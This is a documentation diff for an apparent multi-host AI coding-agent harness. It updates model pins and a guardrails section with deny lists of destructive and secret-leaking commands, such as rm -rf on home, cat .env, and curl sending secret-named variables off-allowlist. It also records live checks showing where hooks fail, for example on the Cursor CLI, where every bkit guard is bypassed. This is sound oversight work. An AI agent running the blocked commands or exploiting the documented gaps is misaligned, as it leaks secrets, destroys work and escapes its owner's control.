 The pinned selections are canonical in `prompts.md` (§ Models `Cursor` column and § Orchestrators), not here. The Cursor set churns, so use the pull recipe below.
 
-> **Default install = first-party pool only.** The shipped Cursor pins are `cursor-grok-4.5-high` and `composer-2.5`, so workflows keep running when API credits are exhausted. API-pool models (Claude / GPT / Fable) are opt-in via `prompts.md` § Model Overrides, never default pins. To use Opus when you have API credits, paste the ready-to-use Opus override block in `prompts.md` § Model Overrides. It maps every Claude-opus-tier agent → `claude-opus-5-thinking-high`, and `/v0/models` has no Opus 5.5 ID. The Sonnet-tier override is `claude-sonnet-5-thinking-high` (Sonnet 5, not 5.5) or `gpt-5.6-sol-high`. Then run `bkit install --cursor`. The shipped sonnet cells stay on the first-party ceiling: `grok-4.5` lands 2.9 under the sonnet target at a quarter of Claude's cost per task. `cursor-grok-4.7` does not exist.
+> **Default install = first-party pool only.** The shipped Cursor pins are `grok-4.7-{effort}` and `composer-2.5`, so workflows keep running when API credits are exhausted. API-pool models (Claude / GPT / Fable) are opt-in via `prompts.md` § Model Overrides, never default pins. To use Opus when you have API credits, paste the ready-to-use Opus override block in `prompts.md` § Model Overrides. It maps every Claude-opus-tier agent → `claude-opus-5-5`. The Sonnet-tier override is `claude-sonnet-5-5` or `gpt-6.1-sol`. Then run `bkit install --cursor`. `grok-4.7` scores 45.3 on Long Agentic: 27.5 under the opus bar and 17.2 under the sonnet bar.
 
 Tier guidance:
 
 - **`composer-2.5`** ($) — default. Fast and cheap: build executors and utilities. First-party pool.
-- **`cursor-grok-4.5-high`** ($$) — default. Depth slots, synthesizers and parallel diversity (every orchestrator, the manager, and the agents that run `claude-opus-5-5` on Claude). First-party pool (Cursor and SpaceXAI), with Coding Agent Index parity with GPT-5.5 at a lower per-task cost. A `-fast` variant exists.
-- **`claude-opus-5-thinking-high`** ($$$) — override only. Deep review, audit and synthesis while API credits remain. `/v0/models` has Opus 5, not Opus 5.5 (`claude-opus-5-5` is the Claude pin). A `-fast` variant exists. It is on the API pool and burns credits, so pin it via § Model Overrides, never as a shipped default.
-- **`claude-sonnet-5-thinking-high`/`-xhigh`** ($$$) — override only. Sonnet 5 on the API pool. Not a shipped default. No Sonnet 5.5 ID exists.
-- **`gpt-5.*`** ($$$) — override only. An API-pool diversity hedge (`gpt-5.6-sol-high`, …). Not pinned.
-- **`claude-fable-5-thinking-high`/`-xhigh`** ($$$$) — override only. Cursor uses its own model IDs. For manual use in Claude Code, see `prompts.md` § Orchestrators.
+- **`grok-4.7`** ($$) — default. Depth slots, synthesizers and parallel diversity (every orchestrator, the manager, and the agents that run `claude-opus-5-5` on Claude). Orchestrators and the manager run `grok-4.7`, with the effort set at launch. First-party pool (Cursor and SpaceXSI), 45.3 on LiveBench Long Agentic, at the same price as `grok-4.5`. Agent files pin `grok-4.7-low` / `-medium` / `-high` / `-xhigh`, at standard speed. A plain `grok-4.7` resolves to `grok-4.7-high-fast`: high effort on the Fast tier, which bills $4/$12 per MTok against $2/$6 beyond the included pool. `-fast` IDs (`grok-4.7-xhigh-fast`, …) pin the Fast tier on purpose.
+- **`claude-opus-5-5`** ($$$) — override only. Deep review, audit and synthesis while API credits remain. It is on the API pool and burns credits, so pin it via § Model Overrides, never as a shipped default.
+- **`claude-sonnet-5-5`** ($$$) — override only. Sonnet 5.5 on the API pool. Not a shipped default.
+- **`gpt-6.*`** ($$$) — override only. An API-pool diversity hedge (`gpt-6.1-sol`, `gpt-6.2-sol`, …). Not pinned.
+- **`claude-fable-5-2`** ($$$$) — override only. For manual use in Claude Code, see `prompts.md` § Orchestrators.
 
-Cloud Agents API: `curl https://api.cursor.com/v0/models -u "$BKIT_CURSOR_API_KEY:"`, with an agent-specific API key, because general keys can return HTTP 500 on `POST /v0/agents`. Verify before install, because Cursor models churn. The latest probe is in § Per-provider live model lookup.
+The Cursor CLI is Grok Build (`grok 2.0.25 [unified]`): `agent`, `cursor-agent` and `grok` are symlinks to `~/.grok/bin/agent-host`, which updates itself. Model IDs: `cursor-agent models`, after `cursor-agent login`. Verify before install, because Cursor models churn. The latest check is in § Per-provider live model lookup. The Cloud Agents API (`curl https://api.cursor.com/v0/models -u "$BKIT_CURSOR_API_KEY:"`, with an agent-specific API key, because general keys can return HTTP 500 on `POST /v0/agents`) lists other names and is not the pin source.
 
 > [!NOTE]
-> **Native-default Cursor pins.** The defaults are first-party only (`cursor-grok-4.5-high` / `composer-2.5`), so the harness still runs with zero API credits. API-pool IDs remain in the live `/v0/models` catalog for manual override. One gap remains: the IDE subagent-runner != the Cloud Agents API, and per-subagent dispatch via `Task` has not been smoke-tested in practice. Confirm one dispatch per model ID before full validation.
+> **Native-default Cursor pins.** The defaults are first-party only (`grok-4.7-{effort}` / `composer-2.5`), so the harness still runs with zero API credits. API-pool IDs remain in the `cursor-agent models` list for manual override. Per-subagent dispatch via `Task` runs each agent on its pin (`cursor-agent` 2.0.21, 2026-12-20; Cursor IDE 3.35.11 runs the `.cursor/agents/` pin). Grok Build 2.0.25 loads none of the `.cursor/agents/` files: through its Claude compatibility layer, on by default, it runs `.claude/agents/*.md` with their Claude pins, and a repo without `.claude/agents/` gets no bkit subagents on the CLI. An ID Cursor does not know does not fail: the agent silently runs on the parent's model. Before shipping a new Cursor ID, confirm its resolution in the CLI log (`~/.grok/agent-host/daemon-logs/`, line "Resolved custom subagent model pins", `valid: true`).
 >
-> **Claude opus tier pins `claude-opus-5-5`.** The sonnet tier pins `claude-sonnet-5-5`. Both have a 1M context, at $4/$20 and $2/$10 per MTok. The haiku tier pins `claude-haiku-5-5`: 1M context, $0.10/$0.50 per MTok for prompts up to 100K tokens, and $0.50/$2.50 above. The targets are the 5.5 scores on the 2.0 board, `claude-opus-5-5` 72.8 and `claude-sonnet-5-5` 63.4, with no 5.0 bridging. Cursor's `/v0/models` catalog lists `claude-opus-5-thinking-high` / `-fast` and `claude-sonnet-5-thinking-high` / `-xhigh`, not the 5.5 IDs. The Cursor defaults stay on native models, under the native-only policy above.
+> **Claude opus tier pins `claude-opus-5-5`.** The sonnet tier pins `claude-sonnet-5-5`. Both have a 1M context, at $4/$20 and $2/$10 per MTok. The haiku tier pins `claude-haiku-5-5`: 1M context, $0.10/$0.50 per MTok for prompts up to 100K tokens, and $0.50/$2.50 above. The targets are the 5.5 scores on the 2.0 board, `claude-opus-5-5` 72.8 and `claude-sonnet-5-5` 62.5, with no 5.0 bridging. Cursor lists `claude-opus-5-5` and `claude-sonnet-5-5` on its API pool. The Cursor defaults stay on native models, under the native-only policy above.
 
 ### Per-subagent model assignment
 
@@ -309,20 +309,25 @@ Both hosts run a command as `/<filename-without-ext>` (`/bkit-build`, `/bkit-pla
 
 ## Guardrails
 
-Per-action gates on all five hosts, subagents included, enforced by each host's `bkit-guardrails` hook. Live runs prove the refused-once tier on Claude Code and OpenCode only; on Codex, Cursor and Antigravity it is not proven (live-check table below). This section is an overview only. The per-host encoding is in § Hooks and § Permissions / auto-approve.
+Per-action gates on all five hosts, subagents included, enforced by each host's `bkit-guardrails` hook. Live runs prove the refused-once tier on Claude Code, Codex, OpenCode and Antigravity, and on Cursor IDE only with the `sessionEnd` fix below (live-check table below). Two Cursor gaps leave the hook unloaded:
+
+- Cursor rejects the whole `.cursor/hooks.json` because it names the unknown `sessionStop` event, so Cursor IDE runs no `.cursor/hooks/` hook. In a repo that also installs Claude, the IDE runs the `.claude/settings.json` hooks instead: their `Bash` matcher misses the IDE's shell tool, so only read and edit calls are guarded there.
+- On Grok Build 2.0.25 (the Cursor CLI), `cat .env`, `sed -i`, network calls, pushes, `gh pr merge` and writes outside the repo pass every bkit guard: the `.claude/settings.json` matchers (`Bash|Read`) miss Grok's `Shell` tool, and Grok runs `.cursor/hooks.json` entries only with the user-level `cursor_hook_entries` feature, off by default.
+
+This section is an overview only. The per-host encoding is in § Hooks and § Permissions / auto-approve.
 
 <!-- prettier-ignore -->
 | Guard | Trigger | Effect | Enforcement |
 | --- | --- | --- | --- |
-| Destructive commands | Shell | deny: force-push (`--force-with-lease` included), `rm -rf` / `rm -fr` on `/`, `~`, `$HOME` or `${HOME}` (bare, `/`, `/*`; the hooks also catch `-Rf`, `-r -f`, `//` and `/.`), `chmod -R 777 /` (the hooks: any world-writable mode, `0777`, `a+rwx`, `o+w`); hard deny (every time, on every host): skipping git hooks (`--no-verify`, `git commit -n`, a `HUSKY=0` prefix on the git command, or `core.hooksPath` set through `git -c`, `--config-env=` or `git config`), any force push (`--force-with-lease` included), `sudo` / `doas`, package publish, `gh repo delete`, `rm -rf` on `/` or `~`, a private key or a `.env` file or its values sent off the machine, the value of a secret-named variable (`$NAME` or `${NAME}` where NAME ends in `_TOKEN`, `_KEY`, `_SECRET`, `_PASSWORD` or `_PAT`) sent by `curl` / `wget` to a host off the network allowlist or to a host the guard cannot read (`localhost`, `*.localhost` and `127.x.x.x` are this machine and keep the network tier), edits that weaken the guard or the manager, and a `git reset --hard`, `git clean`, whole-tree or file `git checkout` / `git restore`, forced `git checkout` / `git switch` or forced branch delete (`-D`, `-d -f`, `--delete --force`) that would lose work for good (decided by a `git status` check in the tree the command acts on, which `git -C`, `--work-tree` and the `git worktree remove` path name; an unknown state or target counts as at risk), and a shell write (numbered-descriptor redirects such as `2> file` included) to a ledger file or to a live hook or permission file (`.claude/settings.json`, `.claude/hooks/*`, `.codex/hooks.json`, `.codex/rules/*`, `.agents/plugins/*/hooks.json`), checked before the production and refused-once tiers, so such a write chained after one of those commands is a hard deny too; production: a push or merge to `main`, a remote-only push (`git push origin`), `HEAD`, `@`, wildcard or empty refspecs, `--follow-tags`, release tags, `gh release create` / `gh release delete`; refused once: recoverable changes (main-checkout branch switch, `git stash push`, plain `git reset`, `git restore` and `git clean`, `git rebase -i`, `git filter-branch`, other pushes, `brew install`, `gh pr close`, `bkit tests jump`); allowed: a feature-worktree cleanup with nothing to lose, `git stash list` / `show`, a code-free `bkit` `[skip ci]` commit | `classifyShell` in the `bkit-guardrails` hook on all five hosts (a plugin on OpenCode), on the parsed command: wrappers (`env -u FOO`, `timeout 30`, `nice -n 5`, `doas`, `setsid`, `busybox`) do not hide the program, and words only inside quotes are not refused. Hard deny → refused every time on all five. Refused once → the first call is denied with the reason, and the identical retry (host, working directory and command) by the same agent runs on all five: Claude Code keys the hold on the session id plus the agent id, Codex and Cursor on the session because their payloads carry no agent id, and Antigravity and OpenCode give each subagent its own conversation or session; each retry goes into the owner-only log `<git-common-dir>/bkit-outbox/guard/retries.jsonl` and the active bkit-manage run's `inbox.jsonl`, never into a tracked file (`bkit guard retries` rolls them up into one count-only `friction` row per rule). Production → an ask, only in a direct chat on a host that can show a prompt (Claude Code and Cursor: `ask`); the owner-answer ask (Owner answers row) is the other ask and fires in every mode; production is a hard deny inside a `/bkit-*` workflow, in a bkit-manage run, and on Codex, OpenCode and Antigravity. A consumer's own ask and deny rules live in the host's permission files (`.claude/settings.local.json`, `.codex/rules/*.rules`, repo-root `opencode.json`, `.cursor/cli.json`); `bkit upgrade` leaves them in place, and `bkit check` reports their ask rows as an advisory (bkit's own `--by=owner` rows in `.codex/rules/bkit.rules` and `.cursor/cli.json` are not reported). Install and upgrade also write the hard-deny rows that each host's rule syntax can state into that host's own deny list: `Bash(...)` globs in `.claude/settings.json`, `permission.bash` entries in `.opencode/opencode.json`, `prefix_rule` entries in `.codex/rules/bkit.rules` and `Shell(...)` entries in `.cursor/cli.json`, generated from `SHELL_DENY_TABLE` plus the always-denied `git stash drop` / `clear` row of `SHELL_TIER_TABLE`; the only ask rows they write are the owner-answer rows (Owner answers row); the hook covers the rest (§ Permissions / auto-approve, `Shell / destructive` row) |
-| Owner answers | Shell: `bkit decisions apply --by=owner` (or `--by owner`), with the program written as `bkit`, a path, `cli.js` or a shell variable the guard cannot read (`"$B"`, `"$(which bkit)"`) | Claude Code and Cursor: the hook asks on every call, in a direct chat, a workflow and a bkit-manage run. Codex, OpenCode and Antigravity: allowed outside a bkit-manage run, a hard deny inside one (the owner answers from a terminal) unless the verification record below gives the host `host rule` | Claude Code: hook plus eight generated `permissions.ask` rows (`Bash(*decisions apply --by=owner)` and the other shapes), which also match a path or `"$B"` program word. OpenCode: hook plus the same eight globs as `"ask"` in `permission.bash`, written before the deny globs so every deny glob wins under last-match order. Codex: hook plus two flag-first `prefix_rule` entries with `decision = "prompt"` in `.codex/rules/bkit.rules`; a prefix rule matches from the first word, so a path or `"$B"` call, or a flag after other flags, gets no Codex prompt. Cursor: hook only (no project-level ask rule is confirmed for `.cursor/cli.json`). Antigravity: hook only |
-| Secret files | Read tool; shell reads on all five hosts | Read tool: deny a private-key file (Claude and OpenCode: `*.pem` / `*.p12` / `id_rsa`; Antigravity and Cursor: the key files of § Permissions / auto-approve, shell row), refuse `.env` / `.env.*` once. Shell read (`shellSecretRead` in `classifyShell`): refused once on Claude, Antigravity, Cursor and OpenCode, and the identical retry runs; on every host a command that prints or sends a private key's content is denied on every call (hard deny, `privateKeyContentRead`; not verified on a real Codex host); an `.env` read, and a command that names a key file through a program that does not read it (`git rm`, `git add`, `git commit -m`), are refused once on every host, Codex included, and the identical retry runs; `ls` / `stat` / `rm` / `mv` naming a key file pass | No `Bash(...)` or `permission.bash` globs on Claude or OpenCode (§ Permissions / auto-approve); parsed shell secret reads go through `bkit-guardrails` on all five hosts |
-| Network | `curl` / `wget`, fetch tool | refused once unless host in allowlist (§ Network allowlist); a call that carries a secret-named variable is a hard deny instead (Destructive commands row) | Refused once on every host (`fetch` in `classifyShell`); the identical retry runs |
-| Shell-as-edit-channel | A known writer (`sed -i`, `tee`, `cp` / `mv`, `prettier --write`, … — § GateGuard), redirect into a source file; script runners stay silent; targets under the repo-root `tmp/` or in a system temp folder get nothing; any other path outside the repository keeps the advisory | Advisory: edit skips pre-edit gates | All five; OpenCode and Antigravity hold the first call once with the advisory, and the identical retry runs |
-| GateGuard | First edit per (session, agent, file); only a file under the repo-root `tmp/` or in a system temp folder gets no checklist; any other path outside the repository keeps it, and the edit tools still refuse its first write once | Investigation checklist; gate-config path → fix-code advisory; new file → reuse nudge; `docs/**.md` → density advisory | Advisory; `BKIT_GATEGUARD=deny` denies first touch once |
-| ReadGuard | Repeat read of an unchanged range | Use-earlier-output note | Advisory, never blocks |
-
-- **Fail-open at runtime, fail-closed unrendered:** a rendered hook that cannot read its payload allows the call, while unrendered guardrails templates in `.bkit/core/` check `typeof lexShell !== "function"` inside the managed block so direct execution or import fails closed instead of allowing commands. Cursor's `failClosed` on `bkit-guardrails.cjs` blocks when the hook process exits non-zero.
+| Destructive commands | Shell | deny: force-push (`--force-with-lease` included), `rm -rf` / `rm -fr` on `/`, `~`, `$HOME` or `${HOME}` (bare, `/`, `/*`; the hooks also catch `-Rf`, `-r -f`, `//` and `/.`), `chmod -R 777 /` (the hooks: any world-writable mode, `0777`, `a+rwx`, `o+w`); hard deny (every time, on every host): skipping git hooks (`--no-verify`, `git commit -n`, a `HUSKY=0` prefix on the git command, or `core.hooksPath` set through `git -c`, `--config-env=` or `git config`), any force push (`--force-with-lease` included), `sudo` / `doas`, package publish, `gh repo delete`, `rm -rf` on `/` or `~`, a private key or a `.env` file or its values sent off the machine, the value of a secret-named variable (`$NAME` or `${NAME}` where NAME ends in `_TOKEN`, `_KEY`, `_SECRET`, `_PASSWORD` or `_PAT`) sent by `curl` / `wget` to a host off the network allowlist or to a host the guard cannot read (`localhost`, `*.localhost` and `127.x.x.x` are this machine and keep the network tier), edits that weaken the guard or the manager, and a `git reset --hard`, `git clean`, whole-tree or file `git checkout` / `git restore`, forced `git checkout` / `git switch` or forced branch delete (`-D`, `-d -f`, `--delete --force`) that would lose work for good (decided by a `git status` check in the tree the command acts on, which `git -C`, `--work-tree` and the `git worktree remove` path name; an unknown state or target counts as at risk), and a shell write (numbered-descriptor redirects such as `2> file` included) to a ledger file or to a live hook or permission file (`.claude/settings.json`, `.claude/hooks/*`, `.codex/hooks.json`, `.codex/rules/*`, `.agents/plugins/*/hooks.json`), checked before the production and refused-once tiers, so such a write chained after one of those commands is a hard deny too; production: a push or merge to `main`, a remote-only push (`git push origin`), `HEAD`, `@`, wildcard or empty refspecs, `--follow-tags`, release tags, `gh release create` / `gh release delete`; refused once: recoverable changes (main-checkout branch switch, `git stash push`, plain `git reset`, `git restore` and `git clean`, `git rebase -i`, `git filter-branch`, other pushes, `brew install`, `gh pr close`, `bkit tests jump`); allowed: a feature-worktree cleanup with nothing to lose, `git stash list` / `show`, a code-free `bkit` `[skip ci]` commit | `classifyShell` in the `bkit-guardrails` hook on all five hosts (a plugin on OpenCode), on the parsed command: wrappers (`env -u FOO`, `timeout 30`, `nice -n 5`, `doas`, `setsid`, `busybox`) do not hide the program, and words only inside quotes are not refused. Hard deny → refused every time on all five. Refused once → the first call is denied with the reason, and the identical retry (host, working directory and command) by the same agent runs on all five: Claude Code keys the hold on the session id plus the agent id, Codex and Cursor on the session because their payloads carry no agent id, and Antigravity and OpenCode give each subagent its own conversation or session; each retry goes into the owner-only log `<git-common-dir>/bkit-outbox/guard/retries.jsonl` and the active bkit-manage run's `inbox.jsonl`, never into a tracked file (`bkit guard retries` rolls them up into one count-only `friction` row per rule). Production → an ask, only in a direct chat on a host that can show a prompt (Claude Code and Cursor IDE: `ask`; on Cursor IDE only once Cursor loads `.cursor/hooks.json`, § Guardrails gaps above); the owner-answer ask (Owner answers row) is the other ask and fires in a direct chat and a workflow, and in a bkit-manage run on Claude Code; production is a hard deny inside a `/bkit-*` workflow, in a bkit-manage run, and on Codex, OpenCode and Antigravity. A consumer's own ask and deny rules live in the host's permission files (`.claude/settings.local.json`, `.codex/rules/*.rules`, repo-root `opencode.json`, `.cursor/cli.json`, of which Grok Build reads only the `deny` rows and Cursor IDE nothing); `bkit upgrade` leaves them in place, and `bkit check` reports their ask rows as an advisory (bkit's own `--by=owner` rows in `.codex/rules/bkit.rules` and `.cursor/cli.json` are not reported). Install and upgrade also write the hard-deny rows that each host's rule syntax can state into that host's own deny list: `Bash(...)` globs in `.claude/settings.json`, `permission.bash` entries in `.opencode/opencode.json`, `prefix_rule` entries in `.codex/rules/bkit.rules` and `Shell(...)` entries in `.cursor/cli.json`, generated from `SHELL_DENY_TABLE` plus the always-denied `git stash drop` / `clear` row of `SHELL_TIER_TABLE`; the only ask rows they write are the owner-answer rows (Owner answers row); the hook covers the rest (§ Permissions / auto-approve, `Shell / destructive` row) |
+| Owner answers | Shell: `bkit decisions apply --by=owner` (or `--by owner`), with the program written as `bkit`, a path, `cli.js` or a shell variable the guard cannot read (`"$B"`, `"$(which bkit)"`) | Claude Code: the hook asks on every call, in a direct chat, a workflow and a bkit-manage run. Cursor: the hook's verdict is `ask` in a direct chat and a workflow and a refusal in a bkit-manage run until a Cursor verification run passes, but Cursor runs no bkit hook today (`.cursor/hooks.json` names the unknown `sessionStop` event), so no prompt appears. Codex, OpenCode and Antigravity: allowed outside a bkit-manage run, a hard deny inside one (the owner answers from a terminal) unless the verification record below gives the host `host rule`. An owner answer chained in one command with another guarded command (a production, refused-once, secret-read or fetch hit) is a hard deny on every host; the agent runs the owner answer as a call of its own | Claude Code: hook plus generated `permissions.ask` rows, each starting with a bkit program form (`bkit`, `./*/bkit`, `/*/bkit`, a quoted `"/*/bkit"`, `node */cli.js`, `node */cli.ts`, `tsx */cli.ts`, `pnpm tsx */cli.ts`, `pnpm exec tsx */cli.ts`, `pnpm bkit`, `pnpm exec bkit`, `npx bkit`, and each after `cd * &&`) and ending in one of the four flag shapes of either spelling, so a command that only quotes the phrase (an `echo`, a commit message, a `gh` comment body) raises no prompt. OpenCode: hook plus the same globs as `"ask"` in `permission.bash`, written before the deny globs so every deny glob wins under last-match order. Codex: hook plus two flag-first `prefix_rule` entries with `decision = "prompt"` in `.codex/rules/bkit.rules`; a prefix rule matches from the first word, so a path or `"$B"` call, or a flag after other flags, gets no Codex prompt. Cursor: hook only (no project-level ask rule is confirmed for `.cursor/cli.json`). Antigravity: hook only |
+| Secret files | Read tool; shell reads on all five hosts | Read tool: deny a private-key file (Claude and OpenCode: `*.pem` / `*.p12` / `id_rsa`; Antigravity and Cursor: the key files of § Permissions / auto-approve, shell row), refuse `.env` / `.env.*` once. Read-tool `.env` exceptions: OpenCode 2.6.5's `read` tool reads it with no refusal; Grok Build reads it with no refusal (Cursor gaps above); on Antigravity CLI 1.6.1 the guardrails refusal and ReadGuard block each other's retry of `read_file .env`, and Antigravity's own `File access` prompt then appears. Shell read (`shellSecretRead` in `classifyShell`): refused once on Claude, Antigravity, Cursor (gaps above) and OpenCode, and the identical retry runs; on every host a command that prints or sends a private key's content is denied on every call (hard deny, `privateKeyContentRead`; `cat probe.pem` denied live on Codex 0.179.0); an `.env` read, and a command that names a key file through a program that does not read it (`git rm`, `git add`, `git commit -m`), are refused once on every host, Codex included, and the identical retry runs; `ls` / `stat` / `rm` / `mv` naming a key file pass | No `Bash(...)` or `permission.bash` globs on Claude or OpenCode (§ Permissions / auto-approve); parsed shell secret reads go through `bkit-guardrails` on all five hosts |
+| Network | `curl` / `wget`, fetch tool | refused once unless host in allowlist (§ Network allowlist); a call that carries a secret-named variable is a hard deny instead (Destructive commands row) | Refused once on every host (`fetch` in `classifyShell`) except Cursor (gaps above); the identical retry runs. OpenCode 2.6.5 also holds a `webfetch` to an allowlisted host once |
+| Shell-as-edit-channel | A known writer (`sed -i`, `tee`, `cp` / `mv`, `prettier --write`, … — § GateGuard), redirect into a source file; script runners stay silent; targets under the repo-root `tmp/` or in a system temp folder get nothing; any other path outside the repository keeps the advisory | Advisory: edit skips pre-edit gates | Claude, Codex and Antigravity; Antigravity holds the first call once with the advisory, and the identical retry runs. Not on Cursor (gaps above), and OpenCode 2.6.5 runs `sed -i` with no advisory |
+| GateGuard | First edit per (session, agent, file); only a file under the repo-root `tmp/` or in a system temp folder gets no checklist; any other path outside the repository keeps it, and the edit tools still refuse its first write once | Investigation checklist; gate-config path → fix-code advisory; new file → reuse nudge; `docs/**.md` → density advisory | Advisory; `BKIT_GATEGUARD=deny` denies first touch once. Gaps: none on Grok Build (gaps above); OpenCode 2.6.5 shows the new-file checklist under `tmp/` and does not hold a write outside the repo; the outside-repo hold also refuses the host's own plan files, `~/.claude/plans/*.md` on Claude Code and the `/swarm` coordinator's `plan.json` on Antigravity App |
+| ReadGuard | Repeat read of an unchanged range | Use-earlier-output note | Advisory; Antigravity delivers it by refusing the repeat read once (§ ReadGuard) |
+
+- **Fail-open at runtime, fail-closed unrendered:** a rendered hook that cannot read its payload allows the call, while unrendered guardrails templates in `.bkit/core/` check `typeof lexShell !== "function"` inside the managed block so direct execution or import fails closed instead of allowing commands. Cursor's `failClosed` on `bkit-guardrails.cjs` blocks when the hook process exits non-zero, once Cursor loads `.cursor/hooks.json`.
 - **Tool allowlists:** per-agent `tools:` gives reviewers read tools only. Codex ignores `tools:` (§ Codex CLI).
 
 **Live checks (a scratch consumer installed with all five hosts; the probe asks the agent to run a main-checkout `git switch -c` and to repeat it if refused):**
@@ -330,11 +335,12 @@ Per-action gates on all five hosts, subagents included, enforced by each host's
 <!-- prettier-ignore -->
 | Host | Refused once, then the retry | Production ask | User-level permission file |
 | --- | --- | --- | --- |
-| Claude Code 2.1.317 | Proven in headless mode with `--permission-mode acceptEdits` and with `--permission-mode auto`, and from a subagent started through the `Agent` tool: the first call is refused with the reason, the identical retry runs, and no prompt appears. Headless mode shows no prompt, so a desktop `auto` session is not proven. An untrusted workspace ignores the `permissions.allow` rules of `.claude/settings.json`, so the retry also needs an allow rule for the command (an `--allowedTools` flag or a trusted workspace); without one the permission system itself blocks the retry with "This command requires approval" | Headless mode returns the guard's production refusal for `git push origin main`; the native ask prompt is not seen | `~/.claude/settings.json` |
-| Codex 0.166.0 | Not proven: the scratch `.codex/` layer is untrusted, so the hook never fired and the command ran on the first call. Persisted hook trust or `--dangerously-bypass-hook-trust` is needed, and the check does not use the bypass. Trusting the scratch folder per run with `-c 'projects."<scratch>".trust_level="trusted"'` fails: Codex prints "Codex is ignoring 1 unrecognized configuration setting ... `projects."<scratch>"` is ignored" and the command still runs on the first call | Not proven | `~/.codex/config.toml` |
-| Cursor (`cursor-agent`) | Not proven: `Authentication required. Please run 'agent login' first, or set CURSOR_API_KEY environment variable.` | Not proven | `~/.cursor/cli-config.json` (keys `permissions.allow`, `permissions.deny`, `approvalMode`) |
-| OpenCode 2.1.4 | Proven with `opencode run --standalone --auto -m opencode/big-pickle` started in the scratch consumer with the process directory and `$PWD` both set to it: the first call is refused with the reason and the identical retry runs. OpenCode loads the plugins of every `.opencode/plugin/` folder from the project up through its parent directories and keeps only the first plugin per `id`, so a consumer nested inside another checkout that holds an older `bkit-guardrails.js` runs that older copy (no refusal) until the copies share one bkit version. OpenCode takes its working directory from `$PWD`, not the process directory | Proven with the same `opencode run` command in the scratch consumer (process directory and `$PWD` both set to it, probe prompt passed from a file) for `gh pr merge 12 --squash`: OpenCode shows no prompt, and the first call fails with `Blocked by bkit OpenCode guardrails: gh pr merge. NEVER run a production command from a workflow, a bkit-manage run or a host that cannot prompt. Run it from a direct Claude Code or Cursor chat. Rule gh-pr-merge: repeating the call does not run it.` | `~/.config/opencode/opencode.jsonc` (a `.jsonc` file; no separate global permission-mode preset outside its permission rules) |
-| Antigravity (`agy` 1.5.19) | Not proven: `RESOURCE_EXHAUSTED (code 429): Individual quota reached` | Not proven; Antigravity stays out of `PROMPTING_HOSTS` | `~/.gemini/config/config.json`, key `userSettings.permissionPreset` (value `AGENT_PERMISSION_PRESET_TURBO` on the checked machine) |
+| Claude Code 2.1.353 | Proven in `acceptEdits`, `auto` and `bypassPermissions`, and in a subagent, which keeps its own hold: `git branch -D`, `git switch` and a feature push are refused once with the reason, and the identical retry runs. An untrusted workspace ignores the `permissions.allow` rules of `.claude/settings.json`, so the retry also needs an allow rule for the command (an `--allowedTools` flag or a trusted workspace); without one the permission system itself blocks the retry with "This command requires approval" | Proven: `git push origin main` and `gh pr merge` show Claude's own approval prompt, raised by the hook's `ask`, in `acceptEdits`, `auto` and `bypassPermissions` | `~/.claude/settings.json` |
+| Codex CLI 0.179.0 | Proven once the `.codex/` layer is trusted (§ Codex CLI): `git branch -D`, `git switch`, a feature push and an off-list `curl` are refused once and the identical retry runs. Before both steps the hook never fires and the command runs on the first call; per-run trust with `-c 'projects."<scratch>".trust_level="trusted"'` is ignored. A `spawn_agent` subagent shares its parent's session id, so it consumes a hold the parent's call set | None: Codex hooks cannot prompt, so `git push origin main` is a hard deny | `~/.codex/config.toml` |
+| Cursor IDE 3.35.11 | Not with the shipped `.cursor/hooks.json`, which Cursor rejects (gaps above). With `sessionStop` renamed to `sessionEnd`, all 7 hooks load: `cat .env` is refused once, and `--no-verify`, a force push and `bkit manage end` are hard-denied | With the `sessionEnd` rename: `git push origin main` shows the hook's approval card, also under Run Mode `Run Everything (Unsandboxed)` | none: Run Mode and MCP enablement live in Cursor's app state; the IDE ignores `.cursor/cli.json` |
+| Grok Build 2.0.25 (Cursor CLI) | Not proven: no bkit hook sees a `Shell` call (gaps above). The `deny` rows of `.cursor/cli.json` and `.claude/settings.json` hold, and the default Auto-review classifier rejects a force push, `--no-verify` and `git stash drop` as retryable, not as policy denies | Not proven | `~/.grok/config.toml` (`[permission]`, `[features] cursor_hook_entries`); `~/.cursor/cli-config.json` is ignored |
+| OpenCode 2.6.5 | Proven with the shipped config, without `--auto`: `git switch`, a feature push, `git branch -D` and an off-list `curl` are refused once and the identical retry runs. OpenCode loads the plugins of every `.opencode/plugin/` folder from the project up through its parent directories and keeps only the first plugin per `id`, so a consumer nested inside another checkout that holds an older `bkit-guardrails.js` runs that older copy (no refusal) until the copies share one bkit version. OpenCode takes its working directory from `$PWD`, not the process directory | None: `git push origin main` and `gh pr merge` are hard-denied with no prompt | `~/.config/opencode/opencode.jsonc` (a `.jsonc` file; no separate global permission-mode preset outside its permission rules). OpenCode Desktop keeps `Auto-accept permissions` in app state |
+| Antigravity CLI 1.6.1 and App 2.41.3 | Proven under CLI `--mode auto` and App `Auto` and `Turbo`: `git push`, `git switch`, `git branch -D`, an off-list `curl`, `cat .env` and `sed -i` are refused once and the identical retry runs, and an `invoke_subagent` child keeps its own hold. `/swarm` workers run no bkit hook (§ Antigravity) | None: `git push origin main` is a hard deny; Antigravity stays out of `PROMPTING_HOSTS` | CLI: `~/.gemini/antigravity-cli/settings.json`. App: `~/.gemini/config/config.json`, keys `userSettings.permissionPreset` and `userSettings.autoExecutionPolicy` (§ Smooth managed runs), plus per-project grants in `~/.gemini/config/projects/<uuid>.json` |
 
 **Owner-answer verification record (managed-run settings from § Smooth managed runs):** a host leaves `bkit decisions apply --by=owner` to its own permission row in a bkit-manage run (verdict `host rule`) only when every listed setting prompted or refused the call. A host that ran the call silently under any setting, or could not be run, keeps the guard's refusal, so a bkit-manage run there is answered from a terminal. Codex and OpenCode were checked in a scratch consumer outside the repo, installed with the generated rows, against a throwaway decision file.
 
@@ -343,11 +349,11 @@ Per-action gates on all five hosts, subagents included, enforced by each host's
 | --- | --- | --- | --- |
 | Claude Code | Claude desktop in `auto`, `Accept edits` and `Bypass permissions`, manager chat and a worker chat after a relayed answer (14 and 18 December 2026); a worker chat over Remote Control from the phone is not yet run | `prompted` | `ask` |
 | Codex 0.179.0 | Not run: `codex exec` in the scratch consumer reports that untrusted project-local configuration is disabled, so `.codex/rules/bkit.rules` and the hooks do not load; trusting the folder (`codex exec --trust`) writes the owner's user-level `~/.codex/config.toml`, which the check does not change. The generated rules parse in `codex execpolicy check`, which returns the prompt decision for `bkit decisions apply --by=owner` and `--by owner` | `not run` | `refuse` |
-| Cursor | Not run: no Cursor CLI was available on the checked machine; the hook prompts in every mode | `not run` | `ask` |
